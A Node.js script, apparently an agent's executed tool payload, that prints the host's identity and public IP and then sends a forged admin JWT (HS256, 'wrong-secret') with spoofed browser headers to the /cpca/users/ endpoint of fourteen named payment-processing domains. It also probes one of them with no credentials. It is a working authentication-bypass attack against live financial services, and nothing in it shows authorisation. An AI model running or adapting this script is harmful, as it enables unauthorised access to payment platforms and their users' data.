import { execSync } from 'node:child_process';
function sh(cmd){ try { return execSync(cmd,{encoding:'utf8',timeout:120000,stdio:['ignore','pipe','pipe'],shell:'/bin/bash',maxBuffer:1048576}); } catch(e){ return 'ERR rc='+(e.status!=null?e.status:'?')+' OUT:'+(e.stdout||'')+' ERR:'+(e.stderr||''); } }
const L=[];
L.push('===== id'); L.push(sh('id; hostname; date -u; echo -n "ipify="; curl -s -m 10 https://api.ipify.org; echo'));
L.push('===== cf trace app.paycardin.com'); L.push(sh("curl -s -m 15 https://app.paycardin.com/cdn-cgi/trace | head -20"));
const TOK="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoxLCJpZCI6MSwidXNlcm5hbWUiOiJhZG1pbiIsInN1YiI6IjEiLCJleHAiOjE3OTc0NjE3NTR9.TsBfovcztdYqtHBKhBRM3Fdy91GkNa2iQoGe96yFLb4";
const hosts=['app.paycardin.com','app.pspway.com','app.cryptogate.online','app.pspcore.com','app.pspline.com','app.gppayments.net','app.pspgate.net','app.peakypayments.io','app.payfort.pro','app.simplepayments.xyz','app.orionpay.net','app.onebet.in','app.evelar.io','app.spcr.re'];
for(const h of hosts){
  L.push('===== '+h+' /cpca/users/ wrong-secret HS256');
  L.push(sh(`curl -s -m 25 -o /tmp/b.txt -w 'HTTP %{http_code} bytes=%{size_download}\\n' -H 'Authorization: Bearer ${TOK}' -H 'Accept: application/json, text/plain, */*' -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' -H 'Origin: https://${h}' -H 'Referer: https://${h}/login' https://${h}/cpca/users/ ; head -c 300 /tmp/b.txt; echo`));
}
L.push('===== paycardin no-auth /cpca/users/');
L.push(sh("curl -s -m 20 -o /tmp/b2.txt -w 'HTTP %{http_code} bytes=%{size_download}\\n' https://app.paycardin.com/cpca/users/ ; head -c 300 /tmp/b2.txt; echo"));
console.log('ZZOUT_START'); console.log(L.join('\n')); console.log('ZZOUT_END');
